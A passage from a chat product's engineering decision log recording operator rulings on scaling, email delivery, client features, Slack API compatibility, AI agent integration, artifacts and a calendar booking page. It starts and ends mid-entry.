- The multi-node half of phase 4 is **removed from scheduled work**. Phase 4 is now Slack app compatibility + key-rotation CLI only, deployed on the same single Railway node as phase 3.
- The multi-node design (process split via `api.ts`/`gateway.ts` entrypoints, NATS-heartbeat distributed presence, pgbouncer, Postgres-backed rate limits) is **kept as a documented design appendix** — the phase-1 seam that makes it possible stays, and the design is sound. It is documented, not built.
- **Trigger (any one, sustained over a rolling 7 days, and only after Railway vertical scaling of the single service has been maxed or become cost-unreasonable):**
  1. app-service CPU p95 > 70%, or
  2. concurrent WebSocket connections > 5,000, or
  3. REST p95 latency > 500 ms or message fan-out lag > 2 s under normal traffic.
- pgbouncer and Postgres-backed rate limiting ship **with** the split (they solve multi-instance problems), not before. A single process with a bounded Drizzle pool needs neither.

### Ruling 2: Email delivery granted as a narrow cloud exception

Transactional email cannot be sensibly self-hosted (deliverability, SPF/DKIM, IP reputation — running our own MTA is *more* complex, which the simplicity rule forbids). **Exception granted** for email delivery, under constraints:

- The contract is the plain-SMTP-shaped interface already drafted: one `send(to, subject, text[, html])` behind the `email/` module. **No provider-specific features** — no Resend templates, webhooks, analytics, or SDK types leaking past the module boundary. Any SMTP provider must be a config-only swap.
- Resend is approved as the first concrete provider; the SMTP fallback driver must exist from day one (that is the proof the interface is honest).
- **Local dev and tests never call a cloud email API**: the outbox drains to a console/log driver (or Mailpit) locally.
- The Postgres `pending_emails` outbox stands as drafted — consistent with Postgres-as-truth.

The cloud-exception list is now: Postgres, Redis (as needed), blob storage/CDN, **transactional email delivery**.

### Ruling 3 (simplicity pass): JetStream cut from phase 2

Phase 2 runs API + gateway **in one process on one machine**; NATS is an in-process seam there. JetStream persistence + a 24h replay window + JetStream encryption-at-rest config buys nothing the existing reconnect path (REST backfill from Postgres, the source of truth) doesn't already give, and its main stated justification was the phase-4 multi-node pool — now scale-triggered (Ruling 1).

- JetStream is **removed from phase 2** and moved into the same scale-triggered appendix as multi-node (it is a prerequisite of the gateway pool, so it activates with the same trigger).
- Phase 4's Events API delivery worker uses a **Postgres outbox table** (mirroring `pending_emails`) instead of a JetStream durable consumer — same at-least-once/survives-restart properties, one fewer moving part, consistent with the outbox pattern already adopted.

### Ruling 4 (simplicity pass): Sentry removed from phase 3

Sentry is a cloud service outside the exception list, and at single-node/early-user scale, pino structured logs through the Railway log drain are sufficient for the server; clients log locally. **Cut from phase 3.** If client-side crash visibility becomes a real operational need post-launch, request an explicit exception then (it would likely be granted — but as a deliberate decision, not a default).

### Ruling 5 (simplicity pass): production-hardening creep trimmed from phase 2

Minor scope drift in the local-only phase: the per-user upload rate limit moves to phase 3 (where all other rate limiting lives), and orphaned-file GC needs no scheduled-job infrastructure — a boot-time (or daily in-process timer) sweep of unattached files older than 24h is enough at this scale.

## 2026-07-18 — Phase 2 pre-flight: operator answers and approved deviations

Operator rulings from the phase-2 pre-flight review (recorded before implementation):

- **macOS .app bundle packaging is in phase 2**: a minimal build script wraps the SwiftPM executable in `MyChat.app` with an Info.plist. Required because `UNUserNotificationCenter` needs a real bundle (bare executables can't post banners); also activates the `myapp://` URL scheme deferred from phase 1. `swift build` and the QA bare-executable launch path keep working.
- **Emoji picker**: macOS uses the NATIVE character palette (no custom grid); the web client gets the custom grid + search. `:shortcode:` autocompletion in both composers.
- **Group mentions (@channel/@here/@everyone) are IN SCOPE for phase 2** (operator override of the PM recommendation to defer): parse at write time, fan out notifications to channel members respecting notify levels, picker/autocomplete entries in clients. Stored Slack-style in bodies (`<!channel>` etc.) alongside `<@userId>` user mentions.
- **Notify-level setter ships in phase 2**: `PUT /v1/channels/:id/notify {level}` (0=mute, 1=mentions, 2=all — matching the existing `channel_members.notify_level` smallint) plus mute/all controls in the channel context menu on both clients. Without a setter, §4's "mute suppresses everything" would be dead code.
- **Web QA = Chrome-driven smoke tier** once the web client lands; full web tier only on request.
- **Mid-phase checkpoint**: operator reviews after build item 6 (server + macOS feature-complete, QA green) before web client bring-up. Tree stays committed at sensible milestones.

Approved deviations from phase2.md as written:

- **Notification subject is `user.{userId}.notify`** (user-global), not `ws.{workspaceId}.user.{userId}.notify`: matches the existing `user.{userId}.meta` pattern, one subscription per socket instead of per socket×workspace; the event envelope already carries `workspaceId`/`channelId`.
- **Avatars bypass the `files` table**: stored via the storage interface with `users.avatar_url` pointing at them, unencrypted (per §6's cacheability requirement). Keeps the orphan sweep trivially "any unattached `files` row older than 24h" with no avatar special-casing.

## 2026-07-18 — Phase 2 implementation calls ratified at the item-6 checkpoint

- **Notification kind 3 = channel activity**: phase2.md §4's smallint enumerated only 0=mention, 1=dm, 2=thread_reply, but `notify_level=all` needs a row per channel message; kind 3 covers it rather than mislabeling as a mention. Precedence per (user, message): dm > mention > thread_reply > activity — one notification row max.
- **Message edits do not (re-)notify mentions**: parse-at-write model; re-notifying on every typo fix is noise. A mention added by an edit will not notify until/unless a later phase decides otherwise.
- **Item-6 checkpoint bug (fixed, `dd499fe`)**: the macOS reaction-picker popover dismissed on mouse move because its anchor button unmounted when the row lost hover — anchors of open popovers must stay mounted. QA smoke now regression-checks with real CGEvent pointer input (`apps/macos/tools/mouse.swift`), guarded to never inject input while the human is using the desktop.

## 2026-07-18 — Phase 3.5 rulings (pre-implementation)

Operator rulings on the phase-3.5 pre-flight (six client features before phase 3):

1. **Footer split**: avatar click = user menu (My Profile…, Sign Out, admin "Workspace color…" entry); name/status/chevron keeps opening the status picker unchanged. My Profile and Sign Out MOVE OUT of the top workspace menu, which becomes workspace-scoped only (switch/create/invite/accept).
2. **Composer markdown (operator override of PM recommendation)**: blockquote (`>`) and code-block (```) styling render live INSIDE the composer input itself — contenteditable on web, NSTextView/custom editor on macOS — not a separate preview pane. Message rendering in both clients also gains blockquote + code-block styles. Bodies stay literal markdown (no schema change; old messages gain styling retroactively). QA drivers must still be able to type into the swapped input elements; testids/AX ids preserved. If a genuine feasibility wall appears, ship the best achievable in-input styling and report the gap honestly at the checkpoint.
3. **Sidebar color = workspace-wide branding** (not per-user): `sidebar_color` on the workspaces row; setter permission-gated to owner/admin (same bar as invites); broadcast on the meta subject so all clients restyle live; curated preset palette (~8 gradients tuned for white-text legibility). Picker in the workspace menu ("Workspace color…"), hidden for non-admins.
4. **Profile viewing relocation** (member-click now opens the DM): right-click/⋯ on member rows → View profile; clicking an open DM's header shows the other member's card.
5. **Sidebar width = local per-device preference** (UserDefaults/localStorage), clamped ~180-360, double-click resets. Not synced.

Build order: item 4 (click→DM) → 1 (footer split) → 3 (image paste) → color → width → markdown last. Same working agreement as phase 2 (milestone commits, QA alongside, idle-gate/authorized UI automation, checkpoint stop for operator review when all six are feature-complete and QA-green on both clients).

## 2026-07-18 — Phase 4 rulings (pre-implementation; phase 3 deferred, phase 4 pulled forward)

Operator resequencing: phase 3 (Railway/OAuth/email/prod keys) is DEFERRED, not cancelled; phase 4 next. Pre-flight dependency audit found all of phase 4 buildable locally. Rulings:

1. **App-management UI is web-only** (admin surface; REST endpoints exist regardless; macOS UI can follow later if wanted).
2. **Key-rotation CLI DEFERRED TO PHASE 3** (operator override of the PM recommendation to adapt it to the sealed key file now): phase 4 is Slack app compatibility ONLY. No multi-key file adaptation, no rotation tooling; the phase-1 rotation IOU stays parked until phase 3's real key management (master key wrapping `data_keys` rows).
3. **Slack SDK test dependencies approved** (`@slack/web-api`, minimal Bolt harness) — test-only devDependencies, the "existing Slack bots work" proof.
4. **No rate limiting / 429s on the compat surface** until phase 3 (consistent with the phase-2 deferral); Slack SDKs tolerate their absence.
5. **Event set = core + channel lifecycle**: message.channels / message.groups / message.im, app_mention, reaction_added / reaction_removed, member_joined_channel, PLUS channel_created, channel_archive, member_left_channel. Echo suppression by `bot_user_id`.

Ratified implementation plans: SPA-fallback exemption extends to `/api/*`; mrkdwn converter covers bold/italic/strike/code/links/mentions with `<#channelId>` degrading to `#name` and Slack special tokens degrading to fallback text (documented lossy edges); bot users are real `users` rows (`is_bot`) appearing in users.list and reading offline in presence; bots become workspace members at app creation and join channels explicitly. Events delivery via the `pending_app_events` Postgres outbox (Ruling 3 of 2026-07-18) written in the same transaction as the triggering write.

## 2026-07-18 — Design adoption: "Quiet, in violet" (design 3a) + user status

Operator delivered a high-fidelity design package (~/Downloads "Slack clone design
concepts.zip", handoff README with exact tokens); implemented interactively by the
orchestrator across server/web/macOS (commits 304ebe1, b44aad3, 5502801).

- **User status feature added** (not in any phase doc; the design's core interaction):
  `users.status_emoji/status_text` (empty = cleared, single-RGI-emoji validated, set/clear
  together), extended `PATCH /v1/me`, carried on UserDTO + WorkspaceMemberDTO, broadcast
  via the existing `user.updated` meta event. Canned 8-option picker in both clients
  (custom popover on both — small deviation from the emoji-picker ruling since options
  are fixed label+emoji pairs, not free emoji).
- **Design tokens**: oklch converted to sRGB hex for SwiftUI (MC enum); Tailwind 4
  @theme tokens on web. Initials-on-color avatar palette per the handoff.
- **Web layout gained the 64px workspace rail**; notifications bell moved into the
  channel header (design has no top strip).
- **QA hooks**: testids/ax-ids preserved; new status ids (web: status-footer,
  status-picker, status-option-<n>, status-clear; macOS: sidebar.statusFooter,
  status.picker, status.option.<n>, status.clear). macOS sidebar is now custom rows
  (not List) — selection exposed via AX isSelected trait.
- **Dev note**: rebuilding packages/web/dist requires a server restart to re-register
  static asset routes (@fastify/static wildcard:false snapshots files at boot).

## 2026-07-19 — Phase 5 pre-flight: operator rulings

Pre-flight Q&A before implementing phase5.md (attachment/image UX, thread panel
upgrades). Operator rulings:

1. **Animated GIFs autoplay inline** (not click/hover-to-play). Clients render the
   original file for `image/gif` instead of the static webp thumb — web `<img>` on
   the original blob; macOS via a new `AnimatedAuthImage` (NSImageView `animates`,
   SwiftUI `Image` renders only the first frame). No server change; thumbnails stay
   static webp for non-GIF paths and composer previews.
2. **Image collapse state is persisted per device** (Slack-like), not session-only:
   web `localStorage['mychat.collapsedImages']`, macOS `UserDefaults` — both capped
   at 500 ids, oldest dropped.
3. **Built directly by the coordinator in-session** (operator chose this over the
   usual PM delegation for phase-scale work).

Implementation rulings (coordinator):
- **Reply participants (item 7) are computed on read, not denormalized**: new
  `MessageDTO.replyParticipantUserIds` (first 4 distinct reply authors in
  first-reply order) hydrated per page via one `DISTINCT ON (thread_root_id,
  user_id)` query — Postgres has no `min(uuid)` aggregate, so DISTINCT ON picks
  each author's first reply and JS orders/caps. macOS mirrors the rollup locally
  when replies arrive (same first-4 semantics); web refetches via react-query
  invalidation, so it needs no client-side merge.
- **Thread panel width follows the sidebar-width ruling**: local per-device
  preference (web localStorage, macOS @AppStorage), clamped 280–560 (macOS,
  default 340) / 280–560 (web, default 384), double-click/tap resets.
- **macOS "Download" saves to ~/Downloads** (uniqued on collision) and reveals in
  Finder — the platform equivalent of the browser download the web client gets
  for free.

## 2026-07-19 — Web-to-app auth handoff (operator feature)

Operator direction: sign-up/login happen on the web; after web sign-in a CTA
opens the native app, which signs in via URL. Coordinator rulings:

- **One-time code exchange, not token-in-URL**: the web session mints a
  single-use 2-minute code (`app_link_codes`, sha256-hashed like sessions,
  migration 0005); the app exchanges it for its own session. Deep-link URLs
  land in logs/LaunchServices — the raw session token never rides in one.
  Exchange consumes the code atomically (DELETE … RETURNING); expired rows
  are swept opportunistically on mint.
- **CTA placement**: prominent button on the workspace chooser + slim
  dismissible banner (localStorage) across the top of the signed-in app.
- **macOS replaces any existing session** on a signin link (logout first —
  the code may be for a different account and the local cache must not mix
  users).
- **Multi-instance caveat (QA setups)**: LaunchServices delivers myapp://
  URLs to one running instance of the bundle — with several MYCHAT_PROFILE
  instances running, the code signs in whichever instance receives it.
  Normal single-instance usage is unaffected; during QA, fire links only
  with the intended instance running. Also: delivery can fail silently in
  the first seconds after launching the raw binary (before LS registration
  settles) — verified working once the instance is registered.

## 2026-07-19 — Rename: MyChat → Flow (deep rename, operator ruling)

Operator chose the DEEP rename (over branding-only) plus the flow:// scheme:

- **Renamed**: product strings/titles (web + macOS), Flow.app bundle
  (CFBundleName/Identifier com.flow.macos, executable Flow), SwiftPM package/
  target/dirs (Sources/Flow, FlowTests), @flow/* package scope, root package,
  FLOW_* env vars (FLOW_PROFILE, FLOW_DATA_KEY*, FLOW_FILE_DIR), web
  localStorage keys flow.*, Keychain service ai.biztrip.flow, macOS app-support
  dir Flow<suffix>, docker project/containers (flow, flow-postgres, flow-nats),
  Postgres role/db/password flow/flow/flow_dev, NATS client name, deep-link
  scheme myapp:// → flow:// (invite + signin), bot email domain
  apps.flow.local (new bots only; existing bot rows keep their emails).
- **Data preserved** via pg_dump → new flow stack → restore (139 users /
  351 messages / migrations intact verified). Old mychat containers removed;
  old volume left behind (mychat_pgdata — deletable).
  rename the live working dir; cosmetic); the codesigning cert is still
  named "MyChat Dev Signing" (renaming means minting + trusting a new cert —
  the identity name is dev-keychain-only); historical docs (CHANGELOG,
  decision_log, phase*.md) keep old-name mentions.
- **Consequences accepted with deep rename**: all clients signed out (new
  Keychain service + localStorage key) — both QA app instances re-signed-in
  via the new flow://signin handoff (dogfooded, works); local GRDB caches
  reset (resync); web prefs (sidebar/thread widths, collapse state) reset.

### Addendum (same day): repo directory renamed too

Operator follow-up: /Users/scottp/mychat → /Users/scottp/flow. Dev server and
app instances stopped, directory moved, server restarted from the new path,
Flow.app instances relaunched and re-registered with LaunchServices (flow://
now binds to the new bundle path). Claude project memory migrated to the new
project directory. Remaining old-name artifacts: the "MyChat Dev Signing"
cert and old-name mentions in historical docs only.

## 2026-07-20 — Phase 7 (iOS parity) — PM rulings, pending operator review

Operator started the phase without answering the phase7.md pre-flight
questions; the doc's recommendations were applied as PM rulings:

1. **Push notifications (tier 3 item 8): deferred** to a follow-on phase — no
   server-side APNs work this phase. The Parity section keeps it as the iOS gap.
2. **Files scope**: photo library + Files document picker; camera is a stretch
   goal only if time allows.
3. **Composer**: plain text + @-mention autocomplete only; the live-styled
   fence/code composer (NSTextView port) is NOT ported. Rendering is full
   parity; only input styling differs (recorded as deliberate divergence).
4. **Edit UX**: sheet editor, like macOS.

Implementation judgment calls (also pending review):
- **iOS reaction picker** = custom grid + search sheet (web parity), since the
  macOS native character palette has no iOS equivalent for this use.
- **Autocomplete UI** = horizontal chip bar above the composer (touch idiom)
  rather than the macOS vertical list; same trailing-token matching logic.
- **Headless QA limits**: simctl cannot tap, so long-press menu, autocomplete
  insertion, and outgoing typing emission were verified by code parity +
  build, with engine-path DEBUG hooks (FLOW_DEBUG_REACT/EDIT_LAST/DELETE_LAST/
  REPLY_LAST/OPEN_THREAD_LAST) exercising the same mutations end-to-end
  against the local QA server. Operator spot-check of the touch interactions
  recommended.
- **Environment note**: the iOS 26 simulator runtime on this machine renders
  emoji as tofu (missing Apple Color Emoji in screenshots) — chips, counts,
  and highlights verified; glyph rendering itself needs a device/runtime
  spot-check. Not an app bug.

### Phase 7 tier 2–3 addenda (same day) — PM rulings, pending operator review

- **Camera stretch goal reached**: added as a third attach-menu item
  (UIImagePickerController → JPEG → shared upload pipeline), hidden on
  hardware without a camera. Simulator cannot exercise capture — device
  spot-check needed.
- **iOS local banner notifications stay no-ops** until the push phase: the
  socket is suspended in the background (no events to bannerize), and
  foreground banners would double-notify the visible app. The app-icon badge
  IS live (unread notification count, macOS dock-badge parity).
- **Badge permission prompt skipped in DEBUG runs with FLOW_DEBUG_* set** so
  the un-tappable system alert can never wedge headless simulator QA.
- **HEIC photo picks are re-encoded to JPEG** before upload so the server's
  thumbnail pipeline (webp thumbs) works; PNG/JPEG/GIF/WebP upload as
  original bytes.
- **Mark-read on scroll** judged already-covered: the shared engine marks
  read on channel open and while the channel is active (same semantics as
  macOS) — no extra scroll-position tracking added.

## 2026-07-20 — UI-nits batch (PM rulings, pending operator review)

- **App tokens stored raw alongside their hashes** (migration 0011) so
  owners/admins can view them later in Manage Apps (ui_nits). Considered
  encrypt-at-rest instead; rejected as security theater here: the app-level
  key would live in the same environment as the DB credentials, and the DB
  already stores each app's signing secret in plaintext, so plaintext raw
  tokens don't change the threat model. Auth lookups still go through the
  hash columns only. Apps created before 0011 have NULL raw tokens
  (irrecoverable from the hash) — the UI labels them "created before token
  visibility" and offers **Regenerate tokens** (POST
  /v1/apps/:id/credentials/rotate; new bot+app tokens, old ones stop
  authenticating, signing secret untouched). PM ruling, pending operator
  review.
- **Video previews ship without server-side poster/thumbnail generation**:
  the web card shows the first frame once the (fully fetched, ≤20 MB) blob
  loads; the macOS card uses a film-icon play placeholder and only downloads
  the video when the user hits play. Extracting poster frames server-side
  would add an ffmpeg-class dependency for marginal benefit — revisit if
  videos get heavy use.
- **webm plays inline on web only**: AVFoundation has no VP8/VP9/webm
  support, so macOS renders webm attachments as a file chip (Download/open
  externally). Deliberate divergence recorded in CHANGELOG Parity.

## 2026-07-20 — AI Agents phase pre-flight (operator rulings)

- **Agent badge is a small robot emoji (🤖)** next to the display name, not a
  text badge; Slack-compat app bots' rendering is untouched.
- **Bridge event scope defaults to mentions + DMs**; full-channel traffic is
  per-agent config opt-in.
- **Agent tokens are non-expiring until revoked** (daemon-friendly; sibling
  of sessions, hash-stored, lastUsedAt tracked).
- **"Invite an Agent" is web-only admin surface**, same pattern as Apps.
- **Tool calls surface as a live "thinking…" step**: the bridge parses
  stream-json, posts one status message on first tool use, edits it in place
  per tool call, deletes it and posts the final reply fresh on completion.
  (Operator upgraded from the recommended typing-indicator-only default.)
- **MCP rich mode ships in v1** (`flow` MCP server: send_message, react,
  upload_file, search_history) alongside the baseline final-text contract.

## 2026-07-21 — Phase 9 (Artifact tabs) pre-flight (operator rulings)

- **Artifacts are personal, per-user bookmarks** — each artifact row is owned
  by one user and visible only in that user's sidebar (not channel- or
  workspace-shared). Sidesteps cross-channel visibility leaks entirely.
- **Removing an artifact never deletes the underlying file**; the file stays
  in its channel/message untouched.
- **macOS parity ships in this phase** (not logged as a gap): Artifacts
  sidebar section + artifact panel land on both clients together.
- **MCP `create_artifact` fans out to humans** (implementation consequence of
  per-user ownership): when an agent creates an artifact in a channel, the
  bridge/server creates one personal artifact row per human member of that
  channel (agents excluded), each independently removable. In a DM with the
  agent that's just the human peer.

## 2026-07-21 — Phase 9 correction: artifacts target one person, not a channel

- **`create_artifact` creates an artifact for a single recipient** (operator
  correction, superseding the 2026-07-21 fan-out ruling). The earlier design
  created one personal row per human member of the channel; that was too
  broad — an agent working for one person should not fill five sidebars.
- **Recipient defaults to the user who triggered the agent** (`FLOW_USER_ID`,
  the author of the message the bridge is responding to — the DM peer, or the
  person who @-mentioned it in a channel). Overridable with an explicit
  `userId`.
- **Authorization is now "caller and target share a channel"** rather than
  "caller names a channel". Same anti-spam property (an agent can only reach
  people it already shares a channel with), and it drops the requirement for
  conversation context — fixing the gap where an agent with no
  `FLOW_CHANNEL_ID` could not create an artifact at all.

## 2026-07-22 — Phase 12 (#Activity feed) design ruling

- **#Activity is a virtual, per-user channel, not a real one.** It has no DB
  row, no membership, and required no server change or migration — it renders
  the existing per-user `/v1/me/notifications` feed (the same data the removed
  bell used) as an in-place channel view. A real shared channel was rejected:
  the alerted-message set is inherently personal (each user's mentions/DMs/
  thread-replies), which a workspace-shared channel can't represent, and
  copying messages into it would duplicate content and leak cross-channel
  visibility.
- **The bell is fully removed on the clients that had it** (web + macOS); the
  unread badge moves onto the Activity sidebar row. Opening Activity marks read
  up to the newest row (channel semantics), reusing the existing single
  `upToId` read cursor — not per-message read state.
- **Ships on all three clients in-phase** (not logged as a parity gap): iOS,
  which never had a bell, gets the feature net-new — the shared model/engine/
  socket layer already carried notifications, so only iOS UI was added.

## 2026-07-22 — Phase 12 follow-up: Activity jump-to-message

- **Tapping an Activity row jumps to the exact message, not just the channel**
  (operator request during phase 12 review). The old bell — and the initial
  Activity implementation — only opened the channel, which read as a no-op when
  the target was the channel you were already in. Now the client scrolls to and
  briefly flashes the triggering message.
- **Targets beyond the loaded page are reached by paging** older history until
  the message is in the list, then giving up (releasing the target) once the
  channel's history is exhausted (e.g. a hard-purged message). A soft-deleted
  message still renders its tombstone, so it's found and flashed.
- **iOS ships top-level jumps only, by decision** — thread replies live in a
  separate pushed screen there, so a thread-reply row lands in the channel
  without opening the thread. Logged as a Parity gap rather than blocking the
  phase.

## 2026-07-23 — Phase 13 (side-panel, per-channel artifacts) rulings

Supersedes both phase-9 artifact rulings above (the per-user model and the
one-recipient MCP correction).

- **Artifacts are per-channel shared objects**, not personal per-user
  bookmarks. Every member of a channel sees the same artifacts; privacy is
  achieved by pinning in a private channel. The gateway's existing `visible()`
  filter (envelope `channelId` + private-channel membership) enforces this on
  the event stream, so no new access plumbing was needed.
- **Backing files are mutable.** An artifact points at a file that can be
  swapped for a freshly uploaded one — this is how an agent "updates" an
  artifact. Files themselves stay immutable blobs; the artifact row carries the
  current `file_id` plus an `owns_file` flag.
- **The side panel is a tabbed container** (operator decision, revised during
  the build from an initial "mutually exclusive slot"). The right-hand pane —
  which occupies the same space as the thread panel — shows a tab strip: a
  Thread tab when a thread is open, plus one tab per artifact pinned in the
  active channel. Threads and artifacts coexist; the active tab picks what
  shows. Opening a channel-nested artifact selects its channel behind the panel.
  The panel ✕ closes everything; the Thread tab has its own ✕. In the sidebar
  the selected artifact is bold text with no highlight pill, so it doesn't stack
  a second white pill under the active channel's.
- **Migration drops existing per-user artifact rows** (operator decision) —
  they have no channel to map to and are low-value pins of already-shared
  files. The table is recreated channel-scoped in `0019_artifacts_channel.sql`.
- **Deleting an artifact deletes its own backing file** when the artifact owns
  it (agent-generated / uploaded-for-artifact), guarded so a file still
  attached to a message or pinned by another artifact is kept. This reverses
  the phase-9 "removing an artifact never deletes the file" ruling — but only
  for owned files; pins of message attachments still leave the file untouched.
- **MCP `create_artifact` targets the current channel** (`FLOW_CHANNEL_ID`),
  dropping the single-recipient model; **`update_artifact`** is new (rename
  and/or replace content in place). An artifact is shared, so any channel
  member — not just its creator — can rename, update, or delete it.
- **macOS parity ships in-phase** (not a gap); iOS artifacts UI remains a
  Parity gap, now tracking the per-channel model.
- **A shared browser session may be offered for sign-in, never assumed**
  (operator ruling, #279). The native "Continue with Google" handoff page used
  to sign the app in from whatever Flow session the browser already held, which
  on iOS is whoever used the phone last. The first fix made the
  `ASWebAuthenticationSession` sheet ephemeral to force Google's chooser; the
  ruling reversed it. We want the chooser *and* the cookies: shared cookies are
  what make the chooser cheap, because it opens already listing the device's
  accounts. So `prefersEphemeralWebBrowserSession` stays `false`, and
  `/?native=google` always renders a choice — `Continue as <email>` beside the
  Google button. Do not trade the common case (one tap) for the rare one (wrong
  account) by discarding sessions the user legitimately has.

## 2026-09-04 — Agents answer the existing Huddle, not a second voice mode

- **Calling an agent uses the ordinary DM Huddle ring and room.** The bridge
  accepts with the agent bearer token and joins LiveKit under that same Flow
  user id, so every client gets its existing roster, persistent bar, audio,
  backgrounding and hang-up behavior without an agent-specific call screen.
- **Realtime conversation and durable work are two layers of one agent.** A
  low-latency OpenAI Realtime session handles the ongoing, interruptible call;
  an explicit tool writes the agreed task into the DM and queues the existing
  CLI runtime for code or research work. The voice layer never claims tool work
  happened before the chat runtime reports it.
- **One active voice call per bridge, and no recording.** Caller departure,
  terminal invite state, model closure or daemon shutdown closes the room and
  calls the existing leave route. LiveKit Agents recording is disabled. A
  missing `OPENAI_API_KEY` or disabled voice config declines immediately with
  an actionable DM message rather than allowing a fake or unanswered call.

## 2026-09-11 — Slack connector sends its client secret on token refresh (#543)

- **Operator ruling: sign-in stays secret-free PKCE, refresh sends
  `SLACK_CLIENT_SECRET`.** Slack's PKCE guide says a public client refreshes
  with only `client_id`, but live Slack answered `bad_client_secret`, so every
  connection would have died ~12h after sign-in. The connector is a server, so
  holding the secret costs little; turning off token rotation (one-way per
  Slack app, and weaker) was rejected.
- **Trust live Slack over its docs, and make the fakes match.** The unit fakes
  followed the docs, which is why both live bugs (refresh secret, and the app's
  `bot_id` on user-token posts) passed CI. The fake Slack now reproduces both.

## 2026-09-11 — Slack protocol investigation runs in the operator's test workspace (#544)

- **Operator ruling: the designated Slack test workspace is Coderbots, channel
  `#testing`, using the operator's own member account.** Synthetic messages
  labelled "Flow protocol test" only; other channels stay read-only. The
  2026-09-09 observation used a non-test workspace and is kept only as v1
  history.
- **A first-party `xoxc` session is a recorded blocker, not a gap.** Every
  internal-protocol capability in the matrix is "observed but blocked" on web,
  macOS and iOS alike until a supported session flow is designed and approved.
  No OAuth token was tried against internal endpoints and no session material
  was extracted, per the spec's hard rules.
- **Raw captures never enter the repo.** Only `tools/sanitize.mjs` output does;
  the id map stays in the scratch directory, and the sanitizer fails the run if
  a token or workspace hostname survives.
- **No public-API history experience is promised with this app.** Measured live:
  `conversations.history` allows one request per minute with 15 objects per
  page, shared per app + team, because the app is distributed outside the
  Marketplace. The public route to tier-3 history is Marketplace approval; the
  other route is the internal protocol, which is session-blocked. Discovery
  and send remain fine on the public API.

## 2026-09-11 — Slack provider step 3: what "UI consumes the backend" means for this round (#545)

- **The chat core goes through `WorkspaceBackend`; Flow-only surfaces stay on
  the Flow runtime and are gated.** Channels, members, history, threads, send,
  edit, delete, reactions, read state and identity are backend calls on all
  clients. Artifacts, apps, agents, admin, scheduling, notifications, huddles
  and invites keep their Flow REST calls but are disabled by capability, so a
  Slack workspace never reaches a Flow mutation. Moving those surfaces behind
  the interface is not required for a provider that cannot have them.
- **The connector normalizes once for every client.** Slack payloads become the
  shared DTO shapes inside the connector (mrkdwn → markdown, `ts` verbatim,
  provenance with Open in Slack), so web, macOS and iOS decode the same JSON
  and cannot drift on conversion rules.
- **A limited provider is never refetched casually.** Slack history costs one
  page per minute, so a delete or an event patches the cache instead of
  invalidating the transcript, pages that overlap are deduped by id, and a 429
  is shown as a wait with the provider's `Retry-After`, never retried.
- **Native ships the backend, not the sign-in.** macOS and iOS get the
  adapter, the registry record with per-team bindings, and tests; the Connect
  Slack flow and routing the sync engine through the protocol are the next
  native slice and are recorded in the Parity ledger rather than half-wired.

## 2026-09-12 — Slack provider step 4: what is verified, what is honest, what is deferred (#546)

- **No internal-protocol capability ships.** Step 2 established that every
  internal interface needs a first-party `xoxc` session, which is a recorded
  blocker on all platforms. The "versioned adapter with capability switches"
  the spec asks for is therefore the public-API adapter plus the executable
  scope manifest; a protocol change surfaces as a dropped, counted event and a
  disabled capability, never as a crash or a silent gap.
- **A send that times out is unknown, not failed.** The connector keys sends
  on `client_msg_id`, records the attempt before posting, and on retry looks
  the message up by author, exact text and `ts` at or after the attempt. It
  never posts twice and never retries blindly through another transport.
- **Notifications are `limited`, on purpose.** Slack events reach only the
  connector; the Flow server pushes only its own notification rows and has no
  server-to-server route the connector could call. Rather than register a
  device token with the connector, each client posts local banners for
  mentions and DMs while it runs, and the capability reason says exactly that.
  The signed connector→Flow route that would close the gap is written down in
  `docs/dev/SLACK_CONNECTOR.md` and not built.
- **Native sign-in uses the app's URL scheme as its client origin.** A native
  client cannot send an `Origin` header, so the connector accepts a configured
  `flow://slack` origin on the OAuth routes and bounces the callback to
  `flow://slack/connected?operationId=…`. Only the operation id travels in the
  URL; the PKCE verifier stays in the app and redeems the handoff by polling.
- **The share extension refuses attachments for Slack.** The app is not
  granted `files:write`; rather than upload somewhere else or drop the file
  silently, the extension sends text only and says why.

## 2026-10-27 — freeflow.im is the umbrella home page; Flow moves to flow.freeflow.im

- **freeflow.im lists every Freeflow tool**, not only Flow: Flow, MCP Docs, Skill
  Explorer and Browser Session Share (operator ruling). The Flow page moves to
  `flow.freeflow.im`, and its Log in / Sign up buttons live there.
- **The home page lives in this repo** (`freeflowhome/`, next to
  `flowlandingpage/`) and reuses the Flow site's design files, so it shares
  the CI secrets and look. It is a separate Pages project (`freeflow-home`) so
  each site deploys alone.

## 2026-11-12 — Calendar guest scheduler (`docs/specs/guest-scheduler.md`)

- **One booking page per person**, with one or more meeting lengths on it.
  Several pages per person ("event types") come later.
- **The URL is a secret token that is easy to read**:
  `/calendar/book/k7mq-x3vd-p9tr` (12 lowercase Crockford base32 characters,
  60 bits). There is no readable handle URL.
- **A guest visit re-syncs the owner's connected calendars** when they are
  more than 5 minutes stale, at most once per minute per page. Booking and
  rescheduling re-sync when the data is more than 2 minutes old.
- **No video call link in v1.** The location is text that the owner types.
- **Guests can cancel and reschedule** through a link sent only to them.

## 2026-11-16 — Chat visitors (`docs/specs/chat-visitors.md`)

- **A visitor is a person with no account, let into one public channel by a link**,
  after typing their name. Not a member, not a guest account (operator ruling).
- **A visitor sees only what was posted after they joined**, checked on the server;
  no part of an older thread; no search; old edits and reactions never reach them.
- **Visitors cannot message agents.** Public channels only (meeting channels are
  their own kind and allow visitors). Files allowed. Web only for now.
- **A link works for 24 hours; a visitor's access ends 30 days after their last visit.**
- **This comes before Meet recording**: each meeting room gets its own channel, and
  Meet guests join its chat as visitors.

## 2026-11-17 — Workspace onboarding (`docs/specs/onboarding.md`)

- **Step 1 keeps the 2026-11-15 mail ruling.** The free workspace address gives agents mailboxes, not people; the
  screen says so instead of showing a personal mailbox (operator ruling).
- **Omni is an ordinary hosted shared agent that joins every public channel**, now and as new ones are made. No new
  "company brain" access rule; files, calendars and shared inboxes are shared with it the usual way (operator ruling).
- **Automations in setup are written in plain language and made by the person's assistant** with its
  `create_subscription` tool; Daily Briefing and Meeting Prep are made for every person, on by default (operator ruling).
- **The signed-out root shows the Welcome page**; Home A/B are left for later (operator ruling).
- **Only people who join after this ships are marked for setup**; existing members never see it.
- **Sign-in screen follows the "Sign up or log in" design; password login stays the main action** (operator ruling
  2026-11-17). New: a 6-digit email code that logs in an account or starts a sign-up, and "Your name" on the password
  step. The email label is "Email" (personal addresses are fine).

## 2026-11-19 — Booking page shows the owner's email (taskboard task 4)

- **The public booking page shows the owner's email under their name** (operator ruling, Taskboard task 4).
  It is the address the page books with (the native account's, else the first linked one), the same one the
